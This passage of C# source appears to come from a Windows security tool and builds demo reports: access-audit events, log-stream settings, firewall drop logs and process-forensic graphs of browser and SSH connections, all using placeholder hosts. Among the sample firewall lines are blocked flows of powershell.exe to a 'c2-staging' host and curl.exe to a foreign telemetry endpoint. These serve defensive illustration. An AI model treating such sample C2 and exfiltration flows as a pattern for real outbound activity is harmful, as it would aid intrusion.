                TimestampUtcIso = nowLocal.ToUniversalTime().ToString("o"),
                TimestampLocal = DateTime.Today.ToString("yyyy-MM-dd") + " 14:21:10",
                VectorKind = "Elevation",
                EventCodeDisplay = "4648 (RunAs)",
                SourceIp = "198.51.100.24",
                Hostname = "bastion-01.corp.example",
                AccountDisplay = "CORP\\netops-oncall",
                PrivilegeDisplay = "RunAs Explicit Creds (4648)",
                StatusBadge = "ELEVATED",
                Detail = "Explicit maintenance credential switch"
            });

            List<AccessLedgerEventRow> live = new List<AccessLedgerEventRow>
            {
                new AccessLedgerEventRow
                {
                    RecordKey = "DEMO:LIVE:RDP",
                    TimestampUtcIso = nowLocal.ToUniversalTime().ToString("o"),
                    TimestampLocal = DateTime.Today.ToString("yyyy-MM-dd") + " 14:25:00",
                    VectorKind = "RDP",
                    EventCodeDisplay = "WTS Session 2 (UDP/3389)",
                    SourceIp = "192.0.2.15",
                    Hostname = "admin-ws.corp.example",
                    AccountDisplay = "CORP\\secops-admin",
                    PrivilegeDisplay = "UAC Admin Split-Token (Live)",
                    StatusBadge = "● LIVE",
                    Detail = "Active RDP Shortpath administrative session",
                    IsLive = true,
                    CallerPid = 1924,
                    CallerProcessName = "svchost.exe",
                    CallerProcessPath = @"C:\Windows\System32\svchost.exe",
                    AssociatedService = "TermService (Remote Desktop Services)"
                },
                new AccessLedgerEventRow
                {
                    RecordKey = "DEMO:LIVE:SSH",
                    TimestampUtcIso = nowLocal.ToUniversalTime().ToString("o"),
                    TimestampLocal = DateTime.Today.ToString("yyyy-MM-dd") + " 14:25:00",
                    VectorKind = "SSH",
                    EventCodeDisplay = "SSH (TCP/22)",
                    SourceIp = "198.51.100.24",
                    Hostname = "bastion-01.corp.example",
                    AccountDisplay = "CORP\\netops-oncall",
                    PrivilegeDisplay = "Active Socket Session",
                    StatusBadge = "● LIVE",
                    Detail = "Active OpenSSH encrypted bastion shell",
                    IsLive = true,
                    CallerPid = 3412,
                    CallerProcessName = "sshd.exe",
                    CallerProcessPath = @"C:\Windows\System32\OpenSSH\sshd.exe",
                    AssociatedService = "sshd (OpenSSH SSH Server)"
                }
            };

            return AccessTopologyEngine.BuildReportFromEvents(
                hist,
                live,
                DateTime.Today.AddDays(-6),
                nowLocal,
                "7d",
                "SECOPS-HOST01",
                true);
        }

        private static SoftwareLogsOverviewReport BuildSampleSoftwareLogsReport()
        {
            string today = DateTime.Today.ToString("yyyy-MM-dd");
            SoftwareLogsOverviewReport rep = new SoftwareLogsOverviewReport
            {
                Policy = new SoftwareLogPolicyConfig
                {
                    MaxSizeMb = 50,
                    RetentionDays = 90,
                    MaxRotations = 14,
                    CompressArchives = true,
                    WriteJsonlMirror = false,
                    SuppressLoopbackNoise = true
                },
                TotalActiveBytes = 4820416,
                TotalArchiveBytes = 1924096,
                TotalArchivesCount = 9,
                TotalFootprintSummary = "Active: 4.60 MB (7 streams) · Archives: 1.83 MB (9 .gz)",
                SelectedFileName = "blocked-alerts.log",
                SelectedTitle = "Blocked Firewall Alerts"
            };

            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "winsecurepc-app.log",
                Title = "Service & Policy Audit",
                Description = "Kernel WFP transactions, Admin authentication & policy changes",
                ActiveBytes = 148992,
                ActiveSizeText = "145.5 KB",
                ArchiveCount = 1,
                ArchiveBytes = 38912,
                ArchiveSummaryText = "1 .gz (38.0 KB)",
                UpdatedLocalText = today + " 14:25:01"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "blocked-alerts.log",
                Title = "Blocked Firewall Alerts",
                Description = "Kernel WFP geo-block, TLD & Quick Block enforcement drops",
                ActiveBytes = 612352,
                ActiveSizeText = "598.0 KB",
                ArchiveCount = 2,
                ArchiveBytes = 245760,
                ArchiveSummaryText = "2 .gz (240.0 KB)",
                UpdatedLocalText = today + " 14:24:54"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "non-us-traffic.log",
                Title = "Non-US & International Flows",
                Description = "Allowed & monitored non-US / FVEY international socket telemetry",
                ActiveBytes = 428032,
                ActiveSizeText = "418.0 KB",
                ArchiveCount = 1,
                ArchiveBytes = 118784,
                ArchiveSummaryText = "1 .gz (116.0 KB)",
                UpdatedLocalText = today + " 14:23:18"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "outbound-internet.log",
                Title = "Outbound Internet Telemetry",
                Description = "Categorized external WAN TCP/UDP sessions & TLS X.509 badges",
                ActiveBytes = 1392640,
                ActiveSizeText = "1.33 MB",
                ArchiveCount = 2,
                ArchiveBytes = 589824,
                ArchiveSummaryText = "2 .gz (576.0 KB)",
                UpdatedLocalText = today + " 14:25:03"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "private-lan.log",
                Title = "Private LAN & Virtual Switches",
                Description = "RFC1918 physical LAN, Hyper-V / WSL2 & VPN tunnel peers (loopback muted)",
                ActiveBytes = 284672,
                ActiveSizeText = "278.0 KB",
                ArchiveCount = 1,
                ArchiveBytes = 79872,
                ArchiveSummaryText = "1 .gz (78.0 KB)",
                UpdatedLocalText = today + " 14:22:40"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "connections.log",
                Title = "Unified Master Flow Ledger",
                Description = "Indexed JSON-lines master history scanned by Blue Team Log Scanner",
                ActiveBytes = 1712128,
                ActiveSizeText = "1.63 MB",
                ArchiveCount = 2,
                ArchiveBytes = 850944,
                ArchiveSummaryText = "2 .gz (831.0 KB)",
                UpdatedLocalText = today + " 14:25:03"
            });
            rep.Streams.Add(new SoftwareLogStreamInfo
            {
                FileName = "access-audit.log",
                Title = "Host Access & Elevation Audit",
                Description = "Correlated RDP (3389), OpenSSH (22), Console & UAC 4672/4648 events",
                ActiveBytes = 241600,
                ActiveSizeText = "235.9 KB",
                ArchiveCount = 0,
                ArchiveBytes = 0,
                ArchiveSummaryText = "0 archives",
                UpdatedLocalText = today + " 14:25:00"
            });

            rep.TailLines.Add(today + " 14:18:09.114 [WFP-DROP] dir=OUT proto=TCP proc=chrome.exe(9840) src=192.0.2.25:54118 dst=198.51.100.63:443 domain=rtb-pixel.example.ru cc=RU rule=\"Disallowed TLD (.ru)\"");
            rep.TailLines.Add(today + " 14:19:02.441 [WFP-DROP] dir=IN  proto=TCP proc=System(4) src=203.0.113.77:48912 dst=192.0.2.25:3389 domain=untrusted-probe.example cc=CN rule=\"Kernel WFP Geo-Block (CN)\"");
            rep.TailLines.Add(today + " 14:20:15.802 [WFP-DROP] dir=OUT proto=TCP proc=msedge.exe(6120) src=192.0.2.25:54209 dst=198.51.100.91:443 domain=cdn-tracker.example.cn cc=CN rule=\"Kernel WFP Geo-Block (CN)\"");
            rep.TailLines.Add(today + " 14:21:38.019 [QUICK-BLK] dir=OUT proto=TCP proc=powershell.exe(7740) src=192.0.2.25:54301 dst=203.0.113.42:443 domain=c2-staging.example.org cc=IR rule=\"Operator Quick Block (203.0.113.0/24)\"");
            rep.TailLines.Add(today + " 14:22:49.553 [WFP-DROP] dir=IN  proto=UDP proc=System(4) src=198.51.100.180:51924 dst=192.0.2.25:445 domain=— cc=RU rule=\"Kernel WFP Geo-Block (RU)\"");
            rep.TailLines.Add(today + " 14:23:57.930 [WFP-DROP] dir=OUT proto=TCP proc=curl.exe(8312) src=192.0.2.25:54410 dst=203.0.113.199:8443 domain=telemetry-ingest.example.ir cc=IR rule=\"Disallowed TLD (.ir)\"");
            rep.TailLines.Add(today + " 14:24:54.217 [LOG-GUARD] stream=blocked-alerts.log buffered_handle=OPEN share=ReadWrite loopback_noise=SUPPRESSED max_mb=50 retention_days=90 gzip=ON");
            return rep;
        }

        private static ProcessForensicReport BuildSampleForensicReport()
        {
            string today = DateTime.Now.ToString("yyyy-MM-dd");
            ProcessForensicReport rep = new ProcessForensicReport
            {
                ProcessId = 9840,
                ParentProcessId = 4120,
                ParentProcessDisplay = "4120 (explorer.exe)",
                ProcessName = "chrome.exe",
                ProcessStatus = "Running",
                CommandLine = "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --utility-sub-type=network.mojom.NetworkService",
                ExecutablePath = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                ExecutableExists = true,
                FileVersion = "131.0.6778.109 (Google LLC)",
                Sha256Hash = "4e81d0a92b7f6c31850e4d29a7b13f880c62d4e19a35b708f12c94e63a8b50d2",
                SignatureSummary = "Signed · Google LLC",
                AssociatedService = "Google Chrome — Network Service Socket Process (handles all tab HTTP/TLS connections)",
                WebsiteVisitedSummary = "https://news-portal.example.com/ — \"Global News, Markets & Tech Portal\" (" + today + " 11:54:00)",
                WebTriggerSummary = "Embedded RTB Ad-Exchange / Cookie-Sync Pixel on news-portal.example.com -> rtb-pixel.example.ru (198.51.100.63:443) [BLOCKED]",
                AdIdSummary = "crid=demo_cr701 · imp=00000000-4b1b-4000-8000-010203040506 · bsw=00000000-bb5e-4000-8000-112233445566",
                PageFrameSummary = "ad-slot-LREC3-iframe_1024 + sync.ad-network.example.com/tag/sync-frame.html + 01234567...safeframe.example.net",
                ServiceDescription = "Website Accessed: https://news-portal.example.com/\nTrigger: RTB Ad-Exchange Pixel -> rtb-pixel.example.ru [BLOCKED]\nAd ID: crid=demo_cr701 · imp=00000000-4b1b-4000-8000-010203040506\nFrame: ad-slot-LREC3-iframe_1024 + sync.ad-network.example.com/tag/sync-frame.html",
                RegistryLocationSummary = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe  (+1 more)",
                RunCountTotal = 68,
                NetworkSessionsLogged = 41,
                RunCountSummary = "68 OS executions (Prefetch: 68 · UserAssist: 29 · Running Now: 14 · Logged Network Flows: 41)",
                LastExecutedLocal = today + " 11:54:00",
                InstallDate = "2026-10-19",
                InstallTime = "09:18:44 Local",
                InstalledByAccount = "NT AUTHORITY\\SYSTEM",
                InstallSourceNote = "Registry Uninstall Key (Google Chrome)"
            };
            rep.RegistryEntries.Add(new ForensicRegistryEntry
            {
                Category = "App Paths",
                RegistryPath = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
                ValueName = "(Default)",
                ValueData = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                LastModifiedLocal = "2026-10-19 09:18:44"
            });
            rep.RegistryEntries.Add(new ForensicRegistryEntry
            {
                Category = "Installed Software",
                RegistryPath = "HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\Google Chrome",
                ValueName = "DisplayName",
                ValueData = "Google Chrome (InstallDate: 20261019)",
                LastModifiedLocal = "2026-10-19 09:18:44"
            });
            rep.ExecutionHistory.Add(new ForensicHistoryEntry
            {
                TimestampLocal = today + " 11:54:00",
                Source = "WinSecurePC Flow Log",
                Detail = "PID 9840 -> 198.51.100.63:443 (rtb-pixel.example.ru) [BLOCKED · .ru TLD]"
            });
            rep.ExecutionHistory.Add(new ForensicHistoryEntry
            {
                TimestampLocal = today + " 11:53:57",
                Source = "Active Process",
                Detail = "Visited https://news-portal.example.com/ -> Ad-Exchange pixel attempted rtb-pixel.example.ru"
            });
            rep.ExecutionHistory.Add(new ForensicHistoryEntry
            {
                TimestampLocal = today + " 08:12:04",
                Source = "Windows Prefetch",
                Detail = "CHROME.EXE-D9F9A214.pf (68 total executions)"
            });

            rep.BrowserUrlHistory.Add(new ForensicBrowserUrlEntry
            {
                VisitTimeLocal = today + " 11:54:00",
                StatusBadge = "INITIATED BLOCK",
                Url = "https://news-portal.example.com/",
                Host = "news-portal.example.com",
                PageTitle = "Global News, Markets & Tech Portal",
                AdAndIdSummary = "YES (Ad/RTB) · crid=demo_cr701 · imp=00000000-4b1b… · bsw=00000000-bb5e…",
                PageFrameSummary = "ad-slot-LREC3-iframe_1024 + sync.ad-network.example.com/tag/sync-frame.html",
                CorrelatedEndpoint = "BLOCKED: rtb-pixel.example.ru (198.51.100.63:443)"
            });
            rep.BrowserUrlHistory.Add(new ForensicBrowserUrlEntry
            {
                VisitTimeLocal = today + " 11:55:52",
                StatusBadge = "URL VISITED",
                Url = "https://github.com/",
                Host = "github.com",
                PageTitle = "GitHub",
                AdAndIdSummary = "—",
                PageFrameSummary = "Top-Level Document",
                CorrelatedEndpoint = "—"
            });

            // Top-Down Rich Flow Chart: Tier 0 (Parent) -> Tier 1 (Chrome) -> Tier 2 (Registry, Website, Child) -> Tier 3 (Ad/Iframe) -> Tier 4 (Blocked Endpoint)
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "parent_4120",
                Kind = "Ancestor",
                Tier = 0,
                Pid = 4120,
                Title = "explorer.exe  (PID 4120)",
                Subtitle = "Originating Desktop Shell Process",
                DetailLine1 = "Exe: C:\\Windows\\explorer.exe",
                DetailLine3 = "Installed: 2024-06-05 15:21:14Z [NTFS]",
                Callout = "SOURCE / PARENT PROCESS (PPID)"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "target_9840",
                Kind = "Target",
                Tier = 1,
                Pid = 9840,
                Title = "chrome.exe  (PID 9840 · Running)",
                Subtitle = "Signed · Google LLC",
                DetailLine1 = "Exe: C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                DetailLine2 = "Cmd: chrome.exe --utility-sub-type=network.mojom.NetworkService",
                DetailLine3 = "Installed: 2026-10-19 13:15:04Z [Uninstall]",
                Callout = "INVESTIGATED PROCESS"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "reg_0",
                Kind = "Registry",
                Tier = 2,
                Pid = 0,
                Title = "Registry: App Paths",
                Subtitle = "HKLM\\...\\CurrentVersion\\App Paths\\chrome.exe",
                DetailLine1 = "Val: (Default)",
                DetailLine2 = "Data: C:\\Program Files\\Google\\Chrome\\...\\chrome.exe",
                DetailLine3 = "Installed: 2026-10-19 13:15:04Z [Reg Key]",
                Callout = "REGISTRY ENTRY"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "web_0",
                Kind = "Website",
                Tier = 2,
                Pid = 0,
                Title = "Website: news-portal.example.com",
                Subtitle = "Global News, Markets & Tech Portal",
                DetailLine1 = "URL: https://news-portal.example.com/",
                DetailLine2 = "Visited: " + today + " 11:54:00",
                Callout = "WEBSITE ACCESSED"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "child_0",
                Kind = "Child",
                Tier = 2,
                Pid = 11204,
                Title = "chrome.exe  (PID 11204)",
                Subtitle = "Child Tab Renderer Sandbox",
                DetailLine1 = "Exe: C:\\Program Files\\Google\\Chrome\\...\\chrome.exe",
                DetailLine2 = "Cmd: chrome.exe --type=renderer --lang=en-US",
                DetailLine3 = "Installed: 2026-10-19 13:15:04Z [NTFS]",
                Callout = "EXECUTED CHILD BINARY"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "adframe_0",
                Kind = "AdFrame",
                Tier = 3,
                Pid = 0,
                Title = "Ad Frame: sync.ad-network.example.com/tag/sync-frame.html",
                Subtitle = "Slot Frame: ad-slot-LREC3-iframe_1024, top_banner-frontpage_1024",
                DetailLine1 = "Ad ID: crid=demo_cr701 · imp=00000000-4b1b-4000-8000-010203040506",
                DetailLine2 = "Page: news-portal.example.com (Click card for all IDs & frames)",
                Callout = "PAGE AD / IFRAME CONTAINER",
                FullDetailsText =
                    "Originating Webpage:   https://news-portal.example.com/\n" +
                    "Webpage Title:         Global News, Markets & Tech Portal\n" +
                    "Visited Timestamp:     " + today + " 11:54:00\n" +
                    "Triggered Connection:  BLOCKED: rtb-pixel.example.ru (198.51.100.63:443)\n\n" +
                    "=== DOM Ad Slot / Iframe Containers (4) ===\n" +
                    "  • top_banner-frontpage_1024\n" +
                    "  • right_rail-frontpage_1024\n" +
                    "  • ad-slot-LREC3-iframe_1024\n" +
                    "  • AdUnit: /10000200/us/portal/main/dt_mid_right_slot\n\n" +
                    "=== Cross-Origin SafeFrame & RTB Cookie-Sync Subframes (3) ===\n" +
                    "  • [Frame Origin: https://news-portal.example.com]  https://sync.ad-network.example.com/tag/sync-frame.html?referrer=https%3A%2F%2Fnews-portal.example.com%2F\n" +
                    "  • [Frame Origin: https://safeframe.example.net]  https://0123456789abcdef0123456789abcdef.safeframe.example.net/safeframe/1-0-46/html/container.html\n" +
                    "  • [Frame Origin: https://rtb-sync.example.org]  https://rtb-sync.example.org/usync.html?gdpr=0&us_privacy=1YNN\n\n" +
                    "=== Extracted Ad, Creative, Impression, Campaign & SSP Sync IDs (6) ===\n" +
                    "  • Creative ID (crid)=demo_cr701\n" +
                    "  • Auction/Imp ID (iid)=00000000-4b1b-4000-8000-010203040506\n" +
                    "  • Campaign ID (campId)=camp_demo_204\n" +
                    "  • Placement ID (placementId)=slot_lrec3_01\n" +
                    "  • BidSwitch Sync ID (bsw_param)=00000000-bb5e-4000-8000-112233445566\n" +
                    "  • Partner Sync ID (sync_id)=00000000-0000-4000-8000-000000000001"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "web_1",
                Kind = "Website",
                Tier = 2,
                Pid = 0,
                Title = "Website: github.com",
                Subtitle = "Active FVEY Web Session",
                DetailLine1 = "URL: https://github.com/",
                DetailLine2 = "Visited: " + today + " 17:37:51",
                Callout = "WEBSITE ACCESSED"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "net_1",
                Kind = "NetAllowed",
                Tier = 3,
                Pid = 0,
                Title = "Endpoint: github.com (140.82.114.4:443)",
                Subtitle = "US · FVEY Ally (Tracked)",
                DetailLine1 = "Trigger: First-party page load / HTTPS session on github.com",
                DetailLine2 = "Flow: OUT TCP -> 140.82.114.4:443 @ 17:37:51",
                Callout = "NETWORK CONNECTION"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "net_0",
                Kind = "NetBlocked",
                Tier = 4,
                Pid = 0,
                Title = "BLOCKED: rtb-pixel.example.ru (198.51.100.63:443)",
                Subtitle = "RU · Blocked TLD (.ru) + GeoIP Policy",
                DetailLine1 = "Trigger: Embedded RTB Ad-Exchange / Cookie-Sync Pixel on news-portal.example.com",
                DetailLine2 = "Flow: OUT TCP -> 198.51.100.63:443 @ 11:54:12",
                Callout = "BLOCKED DESTINATION"
            });

            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "parent_4120", ToId = "target_9840", Label = "SpawnedProcess", IsSpine = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_9840", ToId = "reg_0", Label = "RegistryAccessed", IsDashed = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_9840", ToId = "web_0", Label = "WebsiteVisited", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_9840", ToId = "web_1", Label = "WebsiteVisited", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_9840", ToId = "child_0", Label = "ExecutedBinary", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "web_0", ToId = "adframe_0", Label = "AdIframeLoaded", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "adframe_0", ToId = "net_0", Label = "Ad-Exchange / RTB Pixel", IsDashed = true, IsBlocked = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "web_1", ToId = "net_1", Label = "DirectPageLoad", IsDashed = false });

            return rep;
        }

        private static ProcessForensicReport BuildSampleSshRegistryFlowReport()
        {
            ProcessForensicReport rep = new ProcessForensicReport
            {
                ProcessId = 26864,
                ParentProcessId = 3468,
                ProcessName = "ssh.exe",
                ExecutablePath = "C:\\Windows\\System32\\OpenSSH\\ssh.exe",
                CommandLine = "ssh.exe",
                SignatureSummary = "Signed · Microsoft Catalog SHA-256"
            };

            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "parent_3468",
                Kind = "Ancestor",
                Tier = 0,
                Pid = 3468,
                Callout = "SOURCE / PARENT PROCESS (PPID)",
                Title = "cmd.exe  (PID 3468)",
                Subtitle = "Spawned by explorer.exe (PID 11736)",
                DetailLine1 = "Exe: C:\\Windows\\System32\\cmd.exe",
                DetailLine3 = "Installed: 2026-12-08 13:56:14Z [NTFS]"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "target_26864",
                Kind = "Target",
                Tier = 1,
                Pid = 26864,
                Callout = "INVESTIGATED PROCESS",
                Title = "ssh.exe  (PID 26864 · Running)",
                Subtitle = "Signed · Microsoft Catalog SHA-256 (Microsoft-OneCore-OpenSSH-ClientOnly-Package~31bf3856ad364e35~amd64~~10.0.26100.10248.cat · Genuine MS Root)",
                DetailLine1 = "Exe: C:\\Windows\\System32\\OpenSSH\\ssh.exe",
                DetailLine2 = "Cmd: ssh.exe",
                DetailLine3 = "Installed: 2024-06-05 15:21:14Z [Uninstall]"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "reg_ssh_0",
                Kind = "Registry",
                Tier = 2,
                Pid = 0,
                Callout = "REGISTRY ENTRY",
                Title = "Registry: Installed Software",
                Subtitle = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\4307-9b47-d5cc50009643",
                DetailLine1 = "Val: DisplayName",
                DetailLine2 = "Data: mstsc-4b0a31aa-df6a-4307-9b47-d5cc50009643"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "net_ssh_1",
                Kind = "NetAllowed",
                Tier = 5,
                Pid = 0,
                Callout = "NETWORK CONNECTION",
                Title = "Endpoint: 192.0.2.27:22",
                Subtitle = "LAN · Lab Bastion Subnet",
                DetailLine1 = "1. REG:  LAN / Private RFC1918",
                DetailLine2 = "2. NS:   Local LAN / Gateway DNS",
                DetailLine3 = "3. HOST: 192.0.2.27 [LAN · Local Subnet]"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "net_ssh_2",
                Kind = "NetAllowed",
                Tier = 5,
                Pid = 0,
                Callout = "NETWORK CONNECTION",
                Title = "Endpoint: 192.0.2.27",
                Subtitle = "LAN · Lab Bastion Subnet",
                DetailLine1 = "1. REG:  LAN / Private RFC1918",
                DetailLine2 = "2. NS:   Local LAN / Gateway DNS",
                DetailLine3 = "3. HOST: 192.0.2.27 [LAN · Local Subnet]"
            });
            rep.GraphNodes.Add(new ForensicGraphNode
            {
                Id = "net_ssh_3",
                Kind = "NetAllowed",
                Tier = 5,
                Pid = 0,
                Callout = "NETWORK CONNECTION",
                Title = "Endpoint: local-lan.internal (192.0.2.99)",
                Subtitle = "LAN · Lab Bastion Subnet",
                DetailLine1 = "1. REG:  LAN / Private RFC1918",
                DetailLine2 = "2. NS:   Local LAN / Gateway DNS",
                DetailLine3 = "3. HOST: 192.0.2.99 [LAN · Local Subnet]"
            });

            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "parent_3468", ToId = "target_26864", Label = "SpawnedProcess", IsSpine = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_26864", ToId = "reg_ssh_0", Label = "RegistryAccessed", IsDashed = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_26864", ToId = "net_ssh_1", Label = "NetworkConnection", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_26864", ToId = "net_ssh_2", Label = "NetworkConnection", IsDashed = false });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "target_26864", ToId = "net_ssh_3", Label = "NetworkConnection", IsDashed = false });
            return rep;
        }

        private static ProcessForensicReport BuildSampleAllBrowsersForensicReport()
        {
            string today = DateTime.UtcNow.ToString("yyyy-MM-dd");
            ProcessForensicReport rep = new ProcessForensicReport
            {
                ProcessId = 0,
                ParentProcessId = 4120,
                ParentProcessDisplay = "explorer.exe (PID 4120)",
                ProcessName = "All Browsers & Chrome Accounts",
                ProcessStatus = "Active Unified QUIC/HTTPS",
                ExecutablePath = @"C:\Program Files\Google\Chrome\Application\chrome.exe (+ Edge)",
                ExecutableExists = true,
                SignatureSummary = "Signed · Google LLC & Microsoft Corporation",
                AssociatedService = "3 Profiles / Signed-In Accounts (QUIC UDP/443 + TLS 1.3)"
            };
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "host_0", Kind = "Ancestor", Tier = 0, Pid = 4120, Title = "explorer.exe (PID 4120)", Subtitle = "Interactive Desktop Session Shell", DetailLine1 = @"Exe: C:\Windows\explorer.exe", DetailLine2 = "Microsoft Windows OS Signed", Callout = "HOST USER SESSION" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "br_chrome", Kind = "Target", Tier = 1, Pid = 9840, Title = "chrome.exe (Google Chrome · 2 Windows)", Subtitle = "Signed · Google LLC · QUIC UDP/443 + TCP/443", DetailLine1 = "Profiles Active: Default, Profile 1", DetailLine2 = "SQLite WAL Snapshot: Lock-Free Verified", Callout = "BROWSER ENGINE" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "br_edge", Kind = "Target", Tier = 1, Pid = 6120, Title = "msedge.exe (Microsoft Edge · 1 Window)", Subtitle = "Signed · Microsoft Corporation · HTTPS TCP/443", DetailLine1 = "Profiles Active: Default", DetailLine2 = "Microsoft .cat Catalog Verified", Callout = "BROWSER ENGINE" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "prof_0", Kind = "Registry", Tier = 2, Pid = 9840, Title = "Chrome [Default · /u/0/]", Subtitle = "secops.primary@example.com", DetailLine1 = "Google MultiLogin Slot /u/0/ · Sync Verified", DetailLine2 = "QUIC h3 Alt-Svc Active (UDP/443)", Callout = "BROWSER PROFILE & ACCOUNT" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "prof_1", Kind = "Registry", Tier = 2, Pid = 9840, Title = "Chrome [Profile 1 · /u/1/]", Subtitle = "analyst.triage@example.com", DetailLine1 = "Separate Chrome Window · Slot /u/1/", DetailLine2 = "QUIC h3 Alt-Svc Active (UDP/443)", Callout = "BROWSER PROFILE & ACCOUNT" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "prof_2", Kind = "Registry", Tier = 2, Pid = 6120, Title = "Edge [Default]", Subtitle = "defender.ops@example.org", DetailLine1 = "Entra Work Profile · TLS 1.3 Verified", DetailLine2 = "Active Session Flows: 3", Callout = "BROWSER PROFILE & ACCOUNT" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "w_mail", Kind = "Website", Tier = 3, Title = "mail.google.com/mail/u/0/", Subtitle = "Workspace Inbox · secops.primary@example.com", DetailLine1 = "Transport: QUIC/HTTP3 (UDP 443)", DetailLine2 = "Visited: " + today + " 16:18:04Z", TargetDomain = "mail.google.com", Callout = "WEBSITE ACCESSED" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "w_news", Kind = "Website", Tier = 3, Title = "news-portal.example.com", Subtitle = "Global News & Markets · analyst.triage@example.com", DetailLine1 = "Triggered Cross-Origin RTB Ad Subframe", DetailLine2 = "Visited: " + today + " 16:14:22Z", TargetDomain = "news-portal.example.com", Callout = "WEBSITE ACCESSED" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "w_sec", Kind = "Website", Tier = 3, Title = "security.microsoft.com", Subtitle = "Defender Portal · defender.ops@example.org", DetailLine1 = "Protocol: HTTPS TLS 1.3", DetailLine2 = "Visited: " + today + " 16:19:10Z", TargetDomain = "security.microsoft.com", Callout = "WEBSITE ACCESSED" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "ad_rtb", Kind = "AdFrame", Tier = 4, Title = "Ad Subframe: sync.ad-exchange.example.net", Subtitle = "Slot: right_rail_lrec · crid=demo_701", DetailLine1 = "Attempted Malvertising Redirect -> .ru", DetailLine2 = "Blocked by Built-In Ad & Tracker Policy", TargetDomain = "sync.ad-exchange.example.net", Callout = "AD / IFRAME TRIGGER" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "n_mail", Kind = "NetAllowed", Tier = 5, Title = "mail.google.com (142.250.80.37:443)", Subtitle = "US · Mountain View, CA · FVEY Allowed", DetailLine1 = "OUT UDP/443 (QUIC h3) · Account: secops.primary@example.com", TargetDomain = "mail.google.com", TargetIp = "142.250.80.37", Callout = "ALLOWED DESTINATION" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "n_blk", Kind = "NetBlocked", Tier = 5, Title = "BLOCKED: malvert-track.example.ru (198.51.100.63:443)", Subtitle = "RU · Blocked TLD (.ru) + Ad Domain Policy", DetailLine1 = "OUT UDP/443 (QUIC Blocked) · Account: analyst.triage@example.com", TargetDomain = "malvert-track.example.ru", TargetIp = "198.51.100.63", Callout = "BLOCKED DESTINATION" });
            rep.GraphNodes.Add(new ForensicGraphNode { Id = "n_sec", Kind = "NetAllowed", Tier = 5, Title = "security.microsoft.com (20.190.159.2:443)", Subtitle = "US · Redmond, WA · Microsoft Catalog Trusted", DetailLine1 = "OUT TCP/443 (TLS 1.3) · Account: defender.ops@example.org", TargetDomain = "security.microsoft.com", TargetIp = "20.190.159.2", Callout = "ALLOWED DESTINATION" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "host_0", ToId = "br_chrome", Label = "SpawnedBrowser", IsSpine = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "host_0", ToId = "br_edge", Label = "SpawnedBrowser", IsSpine = true });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "br_chrome", ToId = "prof_0", Label = "ProfileSession" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "br_chrome", ToId = "prof_1", Label = "ProfileSession" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "br_edge", ToId = "prof_2", Label = "ProfileSession" });
            rep.GraphEdges.Add(new ForensicGraphEdge { FromId = "prof_0", ToId = "w_mail", Label = "QUIC /u/0/" });
